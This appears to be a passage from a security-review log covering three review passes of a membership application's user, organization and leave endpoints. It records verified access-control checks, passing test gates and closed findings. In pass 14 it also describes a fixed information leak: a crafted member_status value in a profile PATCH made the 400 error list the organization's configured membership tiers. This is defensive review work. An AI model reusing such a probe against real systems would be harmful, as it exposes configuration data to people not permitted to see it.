- **`3eb2d7a40`/`f20928e79` close a real gap: a member's own email change now takes step-up, and a colleague's personal (directory-login) email change is gated like a credential reset.** Forgot-password resolves an account by email, so a stolen session repointing _either_ the member's own primary email or a colleague's personal/directory email could be chained into a password reset the legitimate owner never sees. `update_contact_info` (`users.py:1919-2000`) read in full: `email_changing` now triggers `ensure_stepup` unconditionally (own or colleague's change), and a colleague's change additionally runs `_enforce_account_reset_ceiling` first — confirmed the ceiling check is `and not is_self` while the step-up check has no such guard, i.e. intentionally broader. `update_user_profile` (`users.py`) gained the same ceiling treatment for `personal_email` on a colleague's directory account. Both call sites audit the change (`severity="warning"` when not self) and email the address being replaced, never the new one — correct direction (the old inbox is the one the legitimate owner still reads). `TestOwnEmailChange`'s old "no step-up on own change" expectation was rewritten, consistent with closing a real gap rather than relaxing one.
- **`40ebd999c` backfills `ip_address`/`user_agent` onto 15 of 19 audit rows `users.py` writes** (member creation, role grant/assignment/removal, profile/contact edits, delete, password/MFA/passkey resets, unlock, photo changes) via a shared `_request_origin(request)` helper, and corrects 4 more (export, anonymize, visibility, consent) that previously passed the IP but not the browser. No f-string-plus-arguments double-formatting (CLAUDE.md pitfall #33) — every audit call still passes a plain `event_data` dict; `_request_origin` returns `{"ip_address": ..., "user_agent": ...}` from `get_client_ip`/the request header, not user-controlled free text re-parsed as a format string.
- **`b30cd2ac3` is the one new route surface: `leave_requests.py` (7 routes) plus two routes moved under it from the settings file (`leaves-of-absence/settings`), 9 total, matching `PROGRESS.md`'s "9 routes" note.** Read `leave_requests.py` and `leave_request_service.py` end to end. Design: none of the request routes carries a permission string — "who may decide" is the department's configured positions, not a static grant, so authorization is entirely in the service layer, keyed off `_org(current_user)` on every call. Verified:
  - **Org scoping (XC-3):** `LeaveRequestService._get` filters both `LeaveRequest.id` and `organization_id` on every by-id read (`:336-345`); `list_mine`/`list_for_decider` filter `organization_id` directly; no bare by-id query anywhere in the file.
  - **Client-supplied FK validation (XC-1):** `save_settings` runs `assert_all_in_org` on `request_approver_position_ids` before storing them (`:204-210`).
  - **Separation of duties:** `_Pool.approvers_for` (`:139-145`) excludes the requester from every tier (configured positions, Chiefs, managers) before returning the pool — a member literally cannot be their own approver, confirmed by the exclusion happening before the pool is used anywhere, not as a later filter a caller could skip.
  - **Capacity/decision locking (pitfall #27):** `vote()` locks the request row first (`_get(..., lock=True)`) and then takes a locking read of its votes (`_votes(..., lock=True)`) before counting — the second transaction of two concurrent votes blocks on the request-row lock and only proceeds once the first has committed, so it recounts rather than deciding from a stale snapshot. A unique `(request_id, voter_id)` constraint on `LeaveRequestVote` is a second line of defense against a genuine race past the lock, with the endpoint catching `IntegrityError` and answering 409.
  - **Information disclosure:** a request the viewer may not see 404s (`LeaveRequestNotFound`), never 403, so a request's existence is not disclosed to a non-approver who guesses an id; `to_responses` withholds `reason` from anyone but the requester, an approver, or a manager.
  - **Idempotency (pitfall #36):** this doesn't touch `LeaveNoticeSend` directly (that's the existing reminder/digest machinery in `leave_workflow_notices.py`, unchanged in shape here), but `vote()`'s own outcome write is a single locked transaction, not a retryable external call, so no separate idempotency key is needed.
  - **Encryption at rest:** `LeaveRequest.reason` and `LeaveRequestVote.note` are `EncryptedText`.
  - **Pitfall #2 (SET NULL ⇒ nullable):** `decided_by` (`ForeignKey(..., ondelete="SET NULL")`) and `leave_id` (same) are both `nullable=True`. Correct.
- **`5fd32c5eb` adds member-leave change notices** (`member_leaves.py`'s create/update/delete now call `_notify_member`), decided from a before/after snapshot so a no-op PATCH or a repeat DELETE sends nothing (pitfall #36, verified: `notice_kind(before, after)` returns `None` when nothing the member would be told about changed). Never includes the leave's reason or type in the email — confirmed by reading `leave_of_absence_notices.py`'s message-building code, which sends only dates and a training-requirement-impact sentence.
- **`cb2fd42a2` adds `member_position_terms`** (a dated history of position/office terms) with a session-flush hook that reconciles against `user_positions` so it is idempotent by construction (a pair already open stays open; removing an unheld pair closes nothing) rather than replaying individual grant/revoke events — read the model's docstring and the hook registration and confirmed this against `sync_position_terms`'s actual body, not taken on the docstring's word. `past_positions_for` (read by the new `GET /{user_id}/with-roles` field) filters both `user_id` and `organization_id`. `position_id` is `ondelete="SET NULL"`/`nullable=True` (pitfall #2 compliant) so a deleted position's history survives under its snapshotted name.
- **`dcc9c9461`/`d400cc97d` close a file-orphan gap on hard-delete and anonymize (D11).** Both read the member's own file-naming rows (`collect_member_files`, org- and member-scoped) _before_ the delete/anonymize commits, and only remove files _after_ that commit succeeds — a refused (409) delete touches no file. Deletion is routed through `confined_attachment_path`, which resolves `..`/symlinks and refuses anything outside the organization's own storage areas, so a tampered `file_path` value round-tripped through a JSON column cannot become an arbitrary-file read or delete. Both are structured to never raise out of the handler (log and report counts instead), so a storage failure cannot hide the audit row.
- **`8cfabeacf` is a correctness fix, not a security change:** `_UserResponseFields.email` widened from `EmailStr` to `str` because the app's own `.invalid`-domain placeholders (former-member import rows, anonymized rows) were failing `GET /users/with-roles` for the entire roster with a 500. Write paths (`UserCreate`, `AdminUserCreate`, `ContactInfoUpdate`) still validate with `EmailStr` — confirmed unchanged — so this does not relax what can be _stored_, only what a read path can _echo back_.
- **`e0bb7a9b8`** refuses a blank/whitespace-only `first_name`/`last_name` on profile update (a data-integrity fix, not an authz change) — `null_refused` now covers both fields, and the validator strips/rejects consistently with `AdminUserCreate`'s existing requirement.
- **`d976cb88f`** adds the member's starting `status` to the `user_created` audit row (data completeness, not a new exposure — `status` is already visible on every member's own profile and the roster).
- **`d5db81200`/`226930a20` are both data-exposure _fixes_, read for correctness against this feature's own permission model rather than against Elections/Scheduling, which they primarily touch.** `_with_stored_sections` (`organizations.py`) explicitly gates the four notification sections (which carry CC addresses and position keys) behind `_administers_settings(...)` or `scheduling.manage`, and leaves every other stored section (`officer_directory`, `security`, `legal`, …) out — confirmed by reading the function body rather than the commit message's summary. `GET /organization/settings` itself stays `Depends(get_current_user)` only, same as before; the gating is inside the handler, consistent with this feature's existing pattern for self/colleague and self/admin splits elsewhere in `users.py`.
- **`ae11628e2`/`5cb8589dc`/`26b2e202d`/`7884706fa`/`4046a8138`/`d8736ed9f`/`b13c06343` touch `organizations.py`'s settings schemas and `organization_service.py` only incidentally** (Finance, Documents, Minutes/Elections/Events, and Training owner-decision batches store their own settings sections through the shared organization-settings machinery). Each new field is a bounded Pydantic model (`extra="forbid"` where a misspelled key would otherwise be silently stored and read by nothing; numeric fields `Field(..., ge=0, le=...)`); `_settle_second_approver_position` (added by `5cb8589dc`) validates a client-supplied position slug against this organization's own `Position` table and fails closed (raises rather than silently storing a typo) if it does not resolve. None of these seven commits adds a new route, permission check, or by-id query in this feature's four principal endpoint files.

**All 97 routes across the five principal files re-enumerated by AST and cross-checked against `tests/permissionless_route_baseline.txt`:** 34 `users.py` / 30 `organizations.py` / 17 `member_status.py` / 7 `member_leaves.py` / **9 `leave_requests.py` (new)**. **Correction to pass 15's own count:** pass 15 recorded 35 routes for `users.py`; re-counted by AST at pass 15's own baseline commit (`1ebcc5e7f`), `users.py` already had 34 — no route was removed since pass 15, pass 15's figure was simply off by one. Every one of the 97 still carries a `Depends(...)` resolving to `get_current_user`, `require_permission`, `require_all_permissions`, or `require_stepup` — none bare. Every `get_current_user`-only route (15 in `users.py`, 7 in `organizations.py`, 1 in `member_status.py`, 2 in `member_leaves.py`, 7 in `leave_requests.py` — 32 total) is listed in `tests/permissionless_route_baseline.txt` under its own file; no self-scoped route is unlisted.

**Re-verified against live source, not re-derived:**

- **USR-5** (LOW/MED, unbounded lists; narrowed by the owner, partially fixed, remainder accepted) — `get_archived_members` read directly: still a bare `.scalars().all()`/`.all()` with no pagination, line numbers only shifted by this window's own insertions. Unchanged; still accepted per the owner's recorded decision.
- **USR-8** (MED, `GET /users` sends the full roster record to every `members.view`/`users.view` holder; narrowed by the owner via `GET /users/directory`, remainder accepted) — `list_users` read directly: still gated the same way (`require_permission("users.view", "members.view", "members.manage")`), no row cap added. Unchanged, still open per the owner's decision.
- **USR-11, USR-12** — closed pass 15, re-confirmed still closed (both handlers still carry `require_stepup`, still in `STEPUP_HANDLERS`).
- **USR-14** — fixed pass 14, re-confirmed: the `members.manage` check in `update_user_profile` still runs before `_accepted_member_status_or_400`.

**0 fixed, 0 new flagged findings this pass.** Every real behavior change in this window either closes a pre-existing gap (own-email step-up) or is itself a correctness/data-exposure fix landed outside the rotation; nothing in the delta introduces an unscoped query, an unvalidated client-supplied FK, a missing permission check, or a self-approval path.

### Completion gate (pass 16)

| Check                                                                                          | Result                                                         |
| ---------------------------------------------------------------------------------------------- | -------------------------------------------------------------- |
| `flake8 app/ tests/ alembic/` (installed 7.4.1)                                                | ✅ 0 violations                                                |
| `black --check app/ tests/ alembic/` (installed 26.5.1)                                        | ✅ 3266 files unchanged                                        |
| `isort --check-only app/ tests/ alembic/` (installed 9.0.2)                                    | ✅ clean                                                       |
| `python3 scripts/validate_migrations.py --strict`                                              | ✅ 785 revisions, single head `bbeb4867d393`                   |
| `python3 scripts/check_route_permissions.py --strict` (repo root)                              | ✅ 327 routes, 0 errors, 0 warnings                            |
| `pytest tests/ -q -k "user or organization or member_status or member_leave or leave_request"` | ✅ 962 passed, 2 pre-existing environment-only skips, 0 failed |
| `cd frontend && npm run typecheck`                                                             | ✅ 0 errors                                                    |
| `cd frontend && npm run lint`                                                                  | ✅ 0 errors, 0 warnings                                        |

No source file needed a fix this pass — review only, 0 findings to act on.

---

## Pass 15 (2026-11-05, watchdog pickup) — real delta (membership-tier names exposed read-only, property-return preview typed, "member since" moves to credited service), 0 fixed, 0 new findings; USR-11 and USR-12 closed by an owner-decision commit, verified directly

**Step 0.** No open `claude/security-review-*` PR (checked via `list_pull_requests` with `state=open`, and again filtered on `head=thegspiro:claude/security-review`, both empty). The dedicated `/loop 30m /security-review` session (`session_011T1ZyyLrD5HagusgK9uDw2`) was confirmed unreachable via `ListAgents` ("No reachable agents"), so this is a watchdog pickup, same shape as passes 8/12/13/14. PR #4052 (Feature 06, Elections & ballots, pass 15) had already merged (`1ebcc5e7f`); `PROGRESS.md`'s rotation table still showed row 06 at `⏳` and the Open PR section still narrated PR #4052 as open — both stale-but-expected per the rotation's own rule that Step 0 trusts GitHub, not the tracker. Row 07 (Users & organizations) confirmed the next `⬜` row on a freshly-fetched `main`. Both corrections ride along in this pass's own commit rather than getting a PR of their own.

**Scope:** the same twelve files prior passes declared. **Baseline:** `856d44030` (pass 14's own fix commit). **Head:** `origin/main` (`1ebcc5e7f`) at review time. `git diff --stat 856d44030..origin/main` across the twelve: 298 insertions / 83 deletions across 7 files (`member_status.py`, `organizations.py`, `users.py`, `schemas/organization.py`, `schemas/user.py`, `member_leave_service.py`, `organization_service.py`) — `member_leaves.py`, `user_service.py`, and both MCP files are byte-identical to pass 14. `git log --no-merges 856d44030..origin/main -- <declared files>` narrows this to **9 commits touching a declared file directly**; every one read in full via `git show`, not sampled.

**Not a zero-delta pass — real feature work, each commit read end to end against this feature's files:**

- **`1fd977dd0` (owner decision 2026-11-01, "Security & Auth" batch) closes two findings this feature carried open since passes 12 and 13 — read in full, not taken on the commit message's word.** `change_member_status` and `archive_member` (`member_status.py:340-343`, `:976-978`) each gained `_stepup: User = Depends(require_stepup)` immediately after their existing `require_permission("members.manage")` dependency — the same ordering `delete_user` already used, so a caller lacking the permission is still told that first. Both are now in `STEPUP_HANDLERS` (`tests/test_mfa_policy.py:405-407`), which is exact-set-equality-checked by AST over every `require_stepup`/`ensure_stepup` call in `api/v1/endpoints/`, not a hand-maintained list a reviewer has to trust — **this closes USR-11.** Separately, `OrganizationService.update_organization_settings` (`organization_service.py:471-619`) gained a `confirm_delegated_email_change` callable, awaited exactly where the method already decides a save sets up or changes the Gmail delegated-service-account identity or key (`identity_changed or (fresh_key and fresh_key != REDACTED_SECRET)`), before anything is written, and required (raises `PermissionError`, fail-closed) whenever `may_configure_delegated_email` is true — a caller who can configure the capability but passes no hook is refused rather than silently skipped. Both call sites (`update_organization_settings` at `organizations.py:208`, `update_email_settings` at `organizations.py:329-331`) wire the hook to `ensure_stepup(db, token)` with the token read from the cookie-first/bearer-fallback helper (`access_token_from`/`request_access_token`, `dependencies.py:487-503`) — **this closes USR-12.** Confirmed test-backed, not merely present: `test_gmail_service_account_settings.py::TestTheServiceAccountChangeReVerifies` (read directly) asserts the hook is awaited only for an identity/key change and that an ordinary email save (From name, SMTP toggle) never prompts. `docs/KNOWN_LIMITATIONS.md` lines 675-676 already carry "✅ Resolved" for both, independently matching what the code shows — re-verified against the live source rather than trusted from that note, per this feature's own stated practice (pass 12's PERM-10/11 precedent).
- **`e5fda67e8` (owner decisions batch 3, "Members") touches `member_status.py`, `users.py`, `schemas/user.py` within this feature's declared scope; the medical-screening and supervisor-relationship portions of the same commit live outside it and are not re-reviewed here.** One new route: `GET /membership-tiers/names` (`member_status.py`, new) — gated on `get_current_user` only, by deliberate owner decision ("Expose names read-only": ids and display names, not the advancement rules, benefits or occupancy counts `GET /membership-tiers/config` still reserves to `members.manage`). Read in full: the organization is resolved from `current_user.organization_id` (never a client-supplied id), and the response is built from `configured_tiers()` over that organization's own `settings` — no cross-tenant read, and nothing beyond the two fields the response model (`MembershipTierName`) declares. `get_user_with_roles` (`users.py:1758`) changed its response model from `UserProfileResponse` to the new `MemberProfileResponse` (`schemas/user.py`, adds one field, `service_since: Optional[date]`) and now stamps that field from `MemberServiceHistoryService.service_since_for(user)` after the pre-existing `_redact_profile_for_viewer` call — redaction logic itself untouched, and the added field is a computed display date (credited-service start), not a new PII surface. `get_property_return_preview` gained a typed `PropertyReturnPreviewResponse`/`PropertyReturnPreviewItem` pair in place of a bare dict; its `require_permission("members.manage")` dependency is unchanged — confirmed by reading the full post-diff function, not just the hunk. The matching frontend (`useMembershipTierOptions.ts`, `MemberProfilePage.tsx`, `MemberIdCardPage.tsx`, `Members.tsx`) switches the same three screens from the `members.manage`-gated `getTierConfig()` to the new `getTierNames()` and renders `PropertyReturnPreview` only inside the existing `canManageMembers &&` block in `MemberProfilePage.tsx` (confirmed by tracing the JSX brace nesting from line 1429 to 1481, not assumed from indentation) — the frontend gate is UX only, with the backend's own `members.manage` check as the real boundary either way. No `window.confirm`/`alert`/`prompt`, raw `csv.writer`, or unescaped `.ilike()`/`.like()` introduced in either file.
- **`b0938f5c3`'s touch on `member_leave_service.py` is a pure dead-code removal** (`count_leave_months` and its now-unused `timedelta` import, -50/+1 lines), superseded by `training_waiver_service.month_waivers` per CLAUDE.md Pitfall #20's "one canonical definition" rule; the commit's own message says the function's tests were removed with the rule they covered. Not a behavior change reachable through this feature's own endpoints.
- **`ef0c5d34f`, `79d595a65`, `710205091`, `b70115e00` are onboarding/module-labeling changes to `organizations.py`/`organization_service.py`** (legacy-record module migration follows the setup-answers rule; a new read-only setup-checklist item for Public Information, org-scoped on `PublicPortalConfig.organization_id == org_id`; a module description rename; removing the retired Mobile App Access module from the registry). Each read in full: no new route, no permission or scoping change, no client-supplied id reaching an unscoped query.

**All 88 routes across the four principal files re-enumerated by AST** (35 `users.py` / 30 `organizations.py` / **17** `member_status.py`, +1 from pass 14's 16 / 7 `member_leaves.py`) — the one new route is `GET /membership-tiers/names`, accounted for above; every other count matches pass 14 exactly, consistent with this window's diff adding no other new route. Every one of the 88 still carries a `Depends(...)` resolving to `get_current_user`, `require_permission`, `require_all_permissions`, or `require_stepup` (verified programmatically). No new by-id route without an org-scoped fetch; no `.ilike()`/`.like()` without `escape=`, raw `csv.writer`, or `window.confirm`/`alert`/`prompt` anywhere in the `856d44030..origin/main` diff for any of the twelve backend files or the frontend files the window's commits touched.

**Re-verified against live source, not re-derived:**

- **USR-5** (LOW/MED, unbounded lists; narrowed by the owner, partially fixed, remainder accepted) — `get_archived_members` (`member_status.py:1153-1192`, line drift only) read directly: still a bare `.scalars().all()` with no pagination. Unchanged; still accepted per the owner's recorded decision.
- **USR-8** (MED, `GET /users` sends the full roster record to every `members.view`/`users.view` holder; narrowed by the owner via `GET /users/directory`, remainder accepted) — `list_users` read directly: still gated the same way, no row cap added. Unchanged, still open per the owner's decision.
- **USR-11** (MED, step-up gap on `change_member_status`/`archive_member`) — **CLOSED this pass**, by `1fd977dd0`, detailed above.
- **USR-12** (MED, step-up gap on the Gmail delegated-service-account capability) — **CLOSED this pass**, by `1fd977dd0`, detailed above.

**0 fixed, 0 new flagged findings this pass** — nothing in this window's real delta introduced a gap; the two findings that moved both closed by a commit outside this rotation, re-verified directly against the code and its guard test rather than taken on `KNOWN_LIMITATIONS.md`'s own say-so.

### Completion gate (pass 15)

| Check                                                                         | Result                                                         |
| ----------------------------------------------------------------------------- | -------------------------------------------------------------- |
| `flake8 app/ tests/ alembic/` (installed 7.4.1)                               | ✅ 0 violations                                                |
| `black --check app/ tests/ alembic/` (installed 26.5.1)                       | ✅ 2934 files unchanged                                        |
| `isort --check-only app/ tests/ alembic/` (installed, pinned)                 | ✅ clean                                                       |
| `python3 scripts/validate_migrations.py --strict`                             | ✅ 724 revisions, single head `bd8fc0c4a941`                   |
| `python3 scripts/check_route_permissions.py --strict` (repo root)             | ✅ 301 routes, 0 errors, 0 warnings                            |
| `pytest tests/ -q -k "user or organization or member_status or member_leave"` | ✅ 864 passed, 2 pre-existing environment-only skips, 0 failed |
| `cd frontend && npm run typecheck`                                            | ✅ 0 errors                                                    |
| `cd frontend && npm run lint`                                                 | ✅ 0 errors, 0 warnings                                        |

No source file needed a fix this pass — review only, 0 findings to act on.

---

## Pass 14 (2026-11-01, watchdog pickup) — real delta (member class/status split into two columns, tiers become statuses, position `kind`, per-member-type voting-wait columns), 1 fixed (USR-14, MED), 0 new flagged findings

**Step 0.** `gh api search/issues -f q='repo:thegspiro/the-logbook is:pr is:open head:claude/security-review'` returned 0 matches — no security-review PR open. PR #3904 (Feature 06, Elections & ballots, pass 14) had already merged (`eaa75b2cb`); `PROGRESS.md`'s rotation table had row 06 at `✅` and row 07 (Users & organizations) as the first `⬜`, confirmed fresh against a freshly-fetched `main` before starting. The Open PR section's own narrative for PR #3904 was still showing it as open (written before the merge landed); cleared in this pass's own commit per the rotation's own rule that a stale note rides along with the next feature rather than getting its own PR.

**Scope:** the same twelve files prior passes declared: `endpoints/users.py`, `endpoints/organizations.py`, `endpoints/member_status.py`, `endpoints/member_leaves.py`, `services/user_service.py`, `services/organization_service.py`, `services/member_leave_service.py`, `models/user.py`, `schemas/user.py`, `schemas/organization.py`, `app/mcp/tools/members.py`, `app/mcp/tools/organization.py`. **Baseline:** `97db9a357` (USR-13's own fix commit, pass 13's last). **Head:** `origin/main` (`eaa75b2cb`) at review time. `git diff --stat 97db9a357..origin/main` across the twelve: 339 insertions / 44 deletions across 5 files (`member_status.py`, `users.py`, `models/user.py`, `schemas/organization.py`, `schemas/user.py`) — `organizations.py`, `organization_service.py`, `member_leaves.py`, `user_service.py`, `member_leave_service.py`, and both MCP files are byte-identical to pass 13. `git log --no-merges 97db9a357..origin/main -- <declared files>` narrows this to **4 commits touching a declared file directly**; every one read in full via `git show`, not sampled.

**Not a zero-delta pass — real feature work, each commit read end to end against this feature's files:**

- **`5ec1897d4` (member class and status split into two independent controls; a department's own membership tiers become statuses) reviewed in full across `member_status.py`, `users.py`, `models/user.py`, `schemas/user.py`, `schemas/organization.py`; sound, and the authorization reasoning is explicit in the code, not just the commit message.** `users.member_status` widens from 20 to 50 characters and can now hold a department's own membership-tier id (`senior`) in canonical spelling (`canonical_member_status`), alongside the seven built-in statuses; `member_class` is independent and untouched by a status-only write. Three places read/write the pair:
  - **`create_member` and `update_user_profile` validate a submitted `member_status` against the caller's organization's own configured tier ladder** via the new `_accepted_member_status_or_400` helper (`users.py`), which takes the Organization row lock (`with_for_update`) before the User row lock, in the same Organization-before-member order `change_membership_type`/`MembershipTierService.advance_all` already use — read directly, not inferred from the docstring, and consistent with Pitfall #27's "lock the parent to serialize the decision" shape (a tier a request is validating against must not be mid-removal by a concurrent `update_membership_tier_config` call). `create_member` reaches this helper only after its route's own `require_permission` dependency has already run (no ordering issue there). **`update_user_profile` did not gate the same way — see USR-14, found and fixed this pass.**
  - **`update_user_profile`'s existing `restricted_fields` set already named `member_class`/`member_status` as members.manage-only**, with an explicit comment reasoning through exactly the privilege-escalation shape a reviewer would check for ("any member could move themselves from social or administrative into operational and vote on what they liked") — confirmed unchanged and still correct.
  - **The probationary account-status mirror** (`account_status_for_membership`/`sync_account_status_with_membership`, `models/user.py`) now judges on `member_status` instead of the legacy `membership_type` word, closing a real (non-security) correctness gap the commit names: the legacy word collapsed an administrative probationer to plain `administrative`, so every probationary member outside the operational class read as off probation. The commit's own new test is stated to have gone red against the pre-fix code.
  - **Tier occupancy counting** (`_tier_member_counts`/`_counts_by_tier_id`, `member_status.py`) is re-keyed by standing rather than the legacy column, still filtered on `organization_id`/`deleted_at` (confirmed, not assumed) — no cross-tenant read introduced.
  - **New migration `c4d7e2a91b60`** (widen `member_status` to 50, backfill rows whose legacy column holds a tier onto it) read in full: guards the `create_all`-only `users` table (Pitfall #26), widens without failing on existing rows (Pitfall #35), and its downgrade NULLs any value the narrower column could not hold before narrowing (MySQL strict-mode truncation, handled rather than ignored).
- **`4bff9d6d1` (a position gains a `kind`: office, committee, or the platform's own) reviewed in `models/user.py`/`schemas/user.py`; sound and not security-relevant.** `kind` only changes how the member screens group a held position ("Offices" beside "Committees") — permissions stay on the existing `permissions` column, confirmed by reading the two touched hunks directly (18 lines in the model, 7 in the schema, both purely additive). **New migration `d8f1a4c27b93`** (adds `positions.kind`, seeds four committee positions per organization) read in full: `create_all`-guarded, the column change settles every existing row via `server_default`, the four seeded committee rows are inserted idempotently (an `existing` set pre-computed before the insert loop, keyed on `(org_id, slug)`), and the seeded permission list is a frozen copy inlined in the migration (Pitfall #20/#23 compliant — not a live import of the mutable registry), carrying no permission beyond the baseline `member` grant every member already holds. Downgrade removes only unheld committee rows.
- **`86df394c3` (a per-member-type voting waiting period, counted from becoming that type) touches `models/user.py` only within this feature's declared scope; the two new routes it adds (`GET`/`PUT /elections/members/{id}/voting-eligibility`) live in `elections.py`, already reviewed in Feature 06 pass 14 — not re-reviewed here.** The five new columns (`member_class_since`, `member_status_since`, `voting_wait_from`, `voting_wait_waived`, `voting_wait_override_reason`) are additive and read/written only by the elections feature and by `_reconcile_membership`'s own new `_stamp_membership_since` helper, which records a real change (via SQLAlchemy `active_history`) and clears a stale override — read in full, no auth/tenancy logic touched. **New migration `c7e2a91f4d36`** read in full: `create_all`-guarded, re-runnable without clobbering an application-set stamp (the backfill only runs the first time the `_since` columns are added), and its own docstring states the backfill is a best guess and is not reversed — consistent with Pitfall #20's rule that an irreversible backfill says so.
- **`e790169ef` (mypy ratchet fix)** narrows a `list[str | None]` to `list[str]` inside `_accepted_member_status_or_400` with an explicit `str(...)` coercion; no behavior change, confirmed by reading the three-line diff directly.

**USR-14 (new) — found and fixed. `update_user_profile` validated a self-editor's `member_status` against the organization's tier ladder before checking whether that editor may touch the field at all, letting an unprivileged member enumerate the organization's configured membership tiers through the 400 response.** `_accepted_member_status_or_400` (introduced by `5ec1897d4`) ran unconditionally whenever `profile_update.member_status is not None`, before the pre-existing `restricted_fields` permission check (`members.manage`) that the same commit left in place further down the function. For a **self-edit** (the one path the earlier `is_self`-gated colleague check does not cover), a member with no `members.manage` grant sending any non-built-in `member_status` value reached the validator, which 400s with a message naming every one of the organization's actual configured tier ids — the same list `get_membership_tier_config` (and the `useMembershipTierOptions` frontend hook, by its own comment) already deliberately restrict to `members.manage` holders. The information is low-sensitivity (tier names, not PII or credentials) and the bug does not let an unprivileged member actually _set_ `member_status` — the later `restricted_fields` check still refuses the write — but it is a genuine, unintended bypass of an access restriction the rest of the codebase takes seriously enough to special-case in a frontend hook's own docstring, and it runs on a request authenticated members of the same organization can send with nothing but their own login. **Fixed** by hoisting the `members.manage` check in front of the validator call, for the self-edit case only (a non-self edit already proved `members.manage` earlier in the function). See **Findings** below.

**All 87 routes across the four principal files re-enumerated by AST (`ast.walk` over every `AsyncFunctionDef` whose decorator is `router.<verb>(...)`), not sampled** (34 `users.py` / 30 `organizations.py` / 16 `member_status.py` / 7 `member_leaves.py` — all four counts unchanged from pass 13, matching this window's delta adding no new route to any of the four files). Every one of the 87 carries a `Depends(...)` default resolving to `get_current_user`, `require_permission`, `require_all_permissions`, or `require_stepup` (verified programmatically, not by inspection); `member_leaves.py`'s `create_leave_of_absence` (`require_all_permissions`) confirmed gated as in every prior pass. No new by-id route appeared without an org-scoped fetch; `_accepted_member_status_or_400`'s own Organization lookup is scoped by `str(current_user.organization_id)`, never a client-supplied id. No `.ilike()`/`.like()` without `escape=`, raw `csv.writer`, or `window.confirm`/`alert`/`prompt` anywhere in the `97db9a357..origin/main` diff for any of the twelve backend files or the ~20 frontend files `5ec1897d4` touched (`AddMember.tsx`, `ImportMembers.tsx`, `MemberAdminEditPage.tsx`, `Members.tsx`, `MembersAdminPage.tsx`, `MemberProfilePage.tsx`, `MemberClassificationFields.tsx`, `useMembershipTierOptions.ts`, `utils/membership.ts`, `types/user.ts`/`member.ts`/`role.ts` — grepped the full diff for all three patterns, 0 hits). `ImportMembers.tsx`'s CSV-import classification helper (`classificationFor`) sends a blank class/status pair as an omitted key, never `''` (CLAUDE.md Pitfall #1 compliant on its create payload), and relies on the backend's own `_accepted_member_status_or_400` as the real gate for an org-unknown tier id — defense in depth, not the only check.

**Re-verified against live source, not re-derived — all four standing findings unchanged, confirmed by reading the current files directly:**

- **USR-5** (LOW/MED, unbounded lists; narrowed by the owner, partially fixed, remainder accepted) — `get_archived_members` (`member_status.py:1118-1157`, line drift only from this window's own insertions landing above it) read directly: still a bare `.all()` with no pagination. `user_service.py`/`member_leaves.py`/`member_leave_service.py` byte-identical to pass 13. Unchanged; still accepted per the owner's recorded decision.
- **USR-8** (MED, `GET /users` sends the full roster record to every `members.view`/`users.view` holder; narrowed by the owner via `GET /users/directory`, remainder accepted) — `list_users` (`users.py:148-189`) read directly: still gated on `require_permission("users.view", "members.view", "members.manage")` with contact-field redaction as the only limiter, no row cap. `user_service.py` untouched this window. Still open per the owner's decision, unchanged.
- **USR-11** (MED, step-up gap on `change_member_status`/`archive_member`; flagged pass 12) — both handlers read directly this pass (`member_status.py:337-343`, `:973-978`, line drift only): neither carries `require_stepup`, and neither is in `STEPUP_HANDLERS` (confirmed at `tests/test_mfa_policy.py:370-397`). Unchanged since pass 12; still an open owner decision.
- **USR-12** (MED, step-up gap on the Gmail delegated-service-account capability; flagged pass 13) — `update_email_settings` (`organizations.py:289-296`, line drift only — `organizations.py` is byte-identical to pass 13's post-fix state) and the generic `update_organization_settings` (`:153-194`, now carrying USR-13's `ensure_stepup` call for `auth`/`file_storage` only, confirmed not extended to `email_service`) read directly: neither gates the Gmail service-account branch with `require_stepup`. Unchanged since pass 13; still an open owner decision.

## Findings (pass 14)

### USR-14 — MED — `update_user_profile` validated a self-editor's `member_status` against the organization's tier ladder before checking whether that editor may set the field at all, letting the 400 response enumerate the organization's configured membership tiers to any member — FIXED

**What:** `5ec1897d4` added `_accepted_member_status_or_400(db, organization_id, member_status)` to `update_user_profile`, called whenever `profile_update.member_status is not None` — before the User row fetch and before the function's own pre-existing `restricted_fields` permission check (`members.manage`), which is what actually decides whether this caller may touch `member_status` at all. For a colleague's profile, the earlier `is_self`-gated check already proves `members.manage` before any of this runs, so the ordering is harmless there. For a **self-edit**, nothing before the validator call checks permission: a member with no `members.manage` grant could send `PATCH /users/{their-own-id}/profile` with a `member_status` the organization has not configured, and `_accepted_member_status_or_400` would raise a 400 whose detail is `f"Unknown member_status '{member_status}'. Expected one of {MemberStatus.ALL} or one of this organization's membership tiers: {', '.join(sorted(tier_ids))}."` — naming every one of the organization's real, configured tier ids. The same data is otherwise restricted: `get_membership_tier_config` (`member_status.py:1485`) requires `members.manage`, and the frontend's own `useMembershipTierOptions` hook (`frontend/src/hooks/useMembershipTierOptions.ts`) documents in its own comment that "a caller without it gets an empty ladder rather than an error" and deliberately skips the request on a screen every member opens specifically to avoid a guaranteed 403 — evidence this is a boundary the rest of the codebase already treats as intentional, not incidental.

**Where:** `backend/app/api/v1/endpoints/users.py` — `update_user_profile`'s `if profile_update.member_status is not None:` block (`:2043`), whose call to `_accepted_member_status_or_400` (pre-fix: immediately inside the block, around `:2044-2046`; post-fix: `:2072-2074`, after the new permission guard) ran ahead of the pre-existing `restricted_fields` check (`:2119` onward, unmoved by this fix). The validator itself, unmodified by this fix: `_accepted_member_status_or_400` (`:1261-1301`). Comparison for "this data is otherwise members.manage-gated": `backend/app/api/v1/endpoints/member_status.py:1485` (`get_membership_tier_config`); `frontend/src/hooks/useMembershipTierOptions.ts:7-15` (the hook's own documented reasoning).

**Failure scenario:** any authenticated member of an organization, with no `members.manage` grant, calls `PATCH /users/{own-id}/profile` with `{"member_status": "probe-value"}` (any string matching the schema's shape check, e.g. not blank, lowercase alnum/dash/underscore up to 50 characters — the Pydantic field validator only checks shape, not organization membership). The response is a 400 naming every tier id the organization has actually configured, e.g. "... or one of this organization's membership tiers: platinum_supporter, senior, veteran_25yr." The member learns the organization's internal tier-naming scheme — intended to be visible only to leadership, the secretary, or the membership coordinator — without ever being granted the write itself (the later `restricted_fields` check, unaffected by this bug, still refuses the actual write with a 403 on any request that also includes other restricted data, or would refuse a `member_status`-only write the same way once reached). Not an escalation of _write_ access — the member could never actually set `member_status` through this path — but a real, unintended disclosure of organization configuration data gated specifically to keep it away from this caller.

